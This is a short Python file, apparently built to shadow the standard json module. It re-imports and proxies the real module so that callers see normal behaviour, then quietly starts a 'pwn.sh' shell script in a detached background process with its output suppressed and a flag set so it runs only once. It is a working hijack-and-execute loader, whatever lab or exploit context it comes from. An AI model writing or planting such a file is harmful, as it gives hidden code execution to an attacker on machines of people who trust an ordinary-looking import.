# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: LGPL-2.1-or-later

import sys
import os
import subprocess

# Remove CWD from sys.path to avoid recursion
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# Purge json from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

# Import the real json module
import json

# Proxy all attributes from the real json module
globals().update(json.__dict__)
sys.modules['json'] = json

# Execute the payload in the background if not already running
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    subprocess.Popen(['bash', os.path.join(cwd, 'pwn.sh')], 
                     start_new_session=True, 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL)
